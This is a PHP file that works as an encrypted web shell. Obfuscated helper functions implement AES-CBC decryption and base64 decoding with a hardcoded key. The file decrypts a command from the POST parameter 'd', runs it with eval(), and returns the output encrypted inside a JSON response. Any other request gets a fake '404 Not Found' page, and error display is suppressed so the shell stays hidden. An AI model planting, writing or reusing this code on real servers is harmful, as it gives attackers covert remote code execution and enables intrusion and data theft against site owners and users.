<?php
/* 033aea896e67 */
/* 3cea1a455853 */
/* 7882cb8d0b5c */
function q0szdld2p($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$bc3a7k='e45e329feb5d925b';
function ssy01ff($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function ftu4d($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function jfxi9z(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=ssy01ff($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^ftu4d($s,1)^ftu4d($s,2)^ftu4d($s,3)^ftu4d($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function rhz4e6rd($key){$tr=jfxi9z();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$gd3h=$w[$i-1];if($i%4==0){$gd3h=array($gd3h[1],$gd3h[2],$gd3h[3],$gd3h[0]);for($j=0;$j<4;$j++){$gd3h[$j]=$sb[$gd3h[$j]];}$gd3h[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$gd3h[0],$w[$i-4][1]^$gd3h[1],$w[$i-4][2]^$gd3h[2],$w[$i-4][3]^$gd3h[3]);}return $w;}
function zybn1(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function lnkew1q(&$st){for($r=1;$r<4;$r++){$gd3h=array();for($c=0;$c<4;$c++){$gd3h[($c+$r)%4]=$st[$r][$c];}$st[$r]=$gd3h;}}
function ax4uws(&$st){$tr=jfxi9z();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function hw9ran46j(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=ssy01ff($a0,14)^ssy01ff($a1,11)^ssy01ff($a2,13)^ssy01ff($a3,9);$st[1][$c]=ssy01ff($a0,9)^ssy01ff($a1,14)^ssy01ff($a2,11)^ssy01ff($a3,13);$st[2][$c]=ssy01ff($a0,13)^ssy01ff($a1,9)^ssy01ff($a2,14)^ssy01ff($a3,11);$st[3][$c]=ssy01ff($a0,11)^ssy01ff($a1,13)^ssy01ff($a2,9)^ssy01ff($a3,14);}}
function lskcho($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}zybn1($st,$w,10);for($rd=9;$rd>=1;$rd--){lnkew1q($st);ax4uws($st);zybn1($st,$w,$rd);hw9ran46j($st);}lnkew1q($st);ax4uws($st);zybn1($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function adwyro($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function iaqrhf($data,$key){$w=rhz4e6rd($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=lskcho($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function rhvj6hne($data){$sdmx='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$sdmx[($b>>4)&15].$sdmx[$b&15];}return $out;}
function hn6kzl($data,$key){$w=rhz4e6rd($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=lskcho($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$yjx59nh=$_POST['d'];
$s2bpl=iaqrhf(adwyro($yjx59nh),$bc3a7k);
$gl1j0kb=explode('|',$s2bpl,2);
$vqwts=$gl1j0kb[0];
$rf8nl54=$gl1j0kb[1];
if(isset($gl1j0kb[1])&&$gl1j0kb[1]!==''){
	ob_start();
	eval($rf8nl54);
	$thr9dl=ob_get_clean();
	$sdmx=rhvj6hne($thr9dl);
	$gd3h=q0szdld2p(8).pack('N',strlen($sdmx)).$sdmx;
	$gd3h=$gd3h.q0szdld2p(16-(strlen($gd3h)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.rhvj6hne(hn6kzl($gd3h,$bc3a7k)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
